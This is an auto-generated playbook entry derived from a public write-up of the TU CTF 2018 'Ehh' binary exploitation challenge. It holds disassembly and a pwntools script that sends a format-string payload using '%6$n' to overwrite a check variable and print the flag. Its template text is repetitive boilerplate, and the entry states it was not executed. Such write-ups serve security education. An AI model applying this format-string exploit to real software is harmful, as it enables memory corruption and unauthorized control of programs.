# Ehh

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7710349A9DBE0276`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2018/pwn/ehh/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/ehh/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Tu CTF 2018
**Difficulty:** 

## Description

Public tu ctf 2018 write-up for Ehh.

## Concept

Reproduce the documented solution for Ehh and recover the flag.

## Objective

Reproduce the documented solution for Ehh and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, pwntools, gdb, file, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
vagrant@amy:~/share/ehh$ file ehh
ehh: ELF 32-bit LSB shared object, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=d50965fb2cafc7eb26ecbce94385e870a05d02eb, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
...

│           0x000006f6      8b8328000000   mov eax, dword [ebx + 0x28] ; [0x28:4]=0x200034 ; '('
│           0x000006fc      83f818         cmp eax, 0x18
│       ┌─ 0x00000713      b800000000     mov eax, 0

...

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux')
# p = process('./ehh')
p = remote('{target_ip}', 12345)

p.recvuntil('here< ')
leak = p.recvuntil('\n').strip()
leak = int(leak, 16)

target_len = 0x18
target_fmt = '%6$n'
buf_fmt = '%{}x'
payload = ''
payload += p32(leak)
payload += buf_fmt.format(target_len - len(payload))
payload += target_fmt

p.sendline(payload)
p.recvuntil('TUCTF')
flag =  'TUCTF' + p.recvuntil('\n')
log.success(flag)
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2018/pwn/ehh/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/ehh/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
